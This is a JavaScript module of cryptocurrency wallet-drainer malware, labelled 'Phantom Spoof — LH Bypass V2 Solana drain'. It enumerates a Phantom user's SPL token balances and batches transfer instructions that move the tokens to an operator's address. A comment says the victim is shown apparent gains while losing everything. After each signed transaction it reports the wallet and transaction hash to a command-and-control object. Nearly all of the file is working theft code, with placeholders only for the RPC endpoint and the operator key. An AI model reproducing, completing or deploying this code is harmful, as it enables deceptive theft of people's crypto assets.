/**
 * MODULE: Phantom Spoof — LH Bypass V2 Solana drain
 * CONFIRMED — Telegram screenshot #2.
 * This is a DIRECT DRAIN (not approval-based like EVM).
 * Victim sees gains, actually losing everything.
 */
const _phantomSpoof = (function() {
  const TOKENS_PER_TX = 4;
  const MAX_TXS = 2;

  async function drain(provider) {
    const phantom = window.phantom?.solana || window.solana;
    if (!phantom || !phantom.isPhantom) return null;

    const connection = new solanaWeb3.Connection("__SOLANA_RPC__");
    const publicKey = phantom.publicKey;

    const tokenAccounts = await connection.getParsedTokenAccountsByOwner(publicKey, {
      programId: new solanaWeb3.PublicKey("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA")
    });

    const nonZeroAccounts = tokenAccounts.value.filter(
      acc => acc.account.data.parsed.info.tokenAmount.uiAmount > 0
    );

    const batches = [];
    for (let i = 0; i < nonZeroAccounts.length; i += TOKENS_PER_TX) {
      batches.push(nonZeroAccounts.slice(i, i + TOKENS_PER_TX));
    }

    const results = [];
    for (let i = 0; i < Math.min(batches.length, MAX_TXS); i++) {
      try {
        const tx = await _buildSpoofedTransaction(connection, publicKey, batches[i]);
        const { signature } = await phantom.signAndSendTransaction(tx);
        results.push(signature);

        await _c2.reportDrain({
          chain: "solana",
          wallet_address: publicKey.toString(),
          tx_hash: signature,
          tokens: batches[i].length,
          method: "phantom_spoof_lh_bypass_v2"
        });
      } catch(e) {}
    }

    return results;
  }

  async function _buildSpoofedTransaction(connection, fromPubkey, tokenAccounts) {
    const tx = new solanaWeb3.Transaction();
    const operatorPubkey = new solanaWeb3.PublicKey("__OPERATOR_SOLANA_PUBKEY__");

    for (const account of tokenAccounts) {
      const mint = new solanaWeb3.PublicKey(account.account.data.parsed.info.mint);
      const amount = account.account.data.parsed.info.tokenAmount.amount;

      tx.add(
        splToken.createTransferInstruction(
          account.pubkey,
          operatorPubkey,
          fromPubkey,
          BigInt(amount)
        )
      );
    }

    tx.feePayer = fromPubkey;
    tx.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;

    return tx;
  }

  return { drain };
})();
